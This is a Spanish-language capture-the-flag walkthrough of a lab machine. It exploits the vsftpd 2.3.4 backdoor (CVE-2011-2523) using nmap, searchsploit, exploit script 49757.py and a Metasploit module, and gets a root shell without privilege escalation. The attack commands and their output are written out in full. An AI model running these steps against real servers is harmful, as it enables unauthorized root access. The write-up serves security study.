# Tproot

Dificulta&#x64;**:** Muy fácil

***

### Reconocimiento

Verificamos conectividad:

```bash
ping -c 1 172.17.0.3
```

Escaneo completo de puertos:

```bash
sudo nmap -p- -sS --min-rate 1000 -vvv -n -Pn 172.17.0.3 -oG allPorts
```

Puertos abiertos:

```
PORT   STATE SERVICE
21/tcp open  ftp
80/tcp open  http
```

Enumeración de versiones:

```bash
sudo nmap -p21,80 -sVC 172.17.0.3 -o targeted
```

Resultado relevante:

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
|_ftp-anon: got code 500 "OOPS: cannot change directory:/var/ftp".
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
```

Buscamos exploits para `vsftpd`:

```bash
searchsploit vsftpd
```

Resultado destacado:

```
vsftpd 2.3.4 - Backdoor Command Execution                   | unix/remote/49757.py
vsftpd 2.3.4 - Backdoor Command Execution (Metasploit)      | unix/remote/17491.rb
```

La versión `vsftpd 2.3.4` es vulnerable a la puerta trasera `CVE-2011-2523`.

***

### Explotación

La vulnerabilidad consiste en que al enviar un usuario que contenga `:)` (smiley), el servicio abre una shell en el puerto `6200` como `root`.

Primero comprobamos el banner FTP:

```bash
nc -v 172.17.0.3 21
```

Salida:

```
Connection to 172.17.0.3 21 port [tcp/ftp] succeeded!
220 (vsFTPd 2.3.4)
```

Descargamos el exploit:

```bash
searchsploit -m 49757
```

El script original usa `telnetlib`. En Python moderno este módulo ya no está disponible, pero se puede instalar `telnetlib3` o usar una versión compatible. Tras resolver las dependencias, ejecutamos el exploit con la IP correcta:

```bash
python 49757.py 172.17.0.3
```

Salida:

```
Success, shell opened
Send `exit` to quit shell
```

Dentro de la shell obtenemos acceso directo como `root`:

```bash
whoami
```

Resultado:

```
root
```

#### Verificación adicional con Nmap

También se puede confirmar la vulnerabilidad con el script de Nmap:

```bash
nmap --script ftp-vsftpd-backdoor -p 21 172.17.0.3
```

Salida relevante:

```
PORT   STATE SERVICE
21/tcp open  ftp
| ftp-vsftpd-backdoor:
|   VULNERABLE:
|   vsFTPd version 2.3.4 backdoor
|     State: VULNERABLE (Exploitable)
|     IDs:  BID:48539  CVE:CVE-2011-2523
|       vsFTPd version 2.3.4 backdoor, this was reported on 2011-07-04.
|     Disclosure date: 2011-07-03
|     Exploit results:
|       Shell command: id
|       Results: uid=0(root) gid=0(root) groups=0(root)
```

#### Alternativa con Metasploit

```bash
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 172.17.0.3
set LHOST 172.17.0.1
run
```

Es necesario definir `LHOST` para el payload.

***

### Escalada de privilegios

No se necesita escalada adicional. La puerta trasera de `vsftpd 2.3.4` ya ejecuta comandos como `root`. El propio exploit y el script de Nmap lo confirmaron:

```
uid=0(root) gid=0(root) groups=0(root)
```

***

### Resumen

* Servicios: FTP `vsftpd 2.3.4` y HTTP Apache `2.4.58`.
* Vulnerabilidad: `CVE-2011-2523` — puerta trasera en `vsftpd 2.3.4`.
* Explotación: ejecutar `python 49757.py 172.17.0.3` y obtener shell como `root`.
* Resultado: shell como `root` directamente.
* No requiere escalada de privilegios.

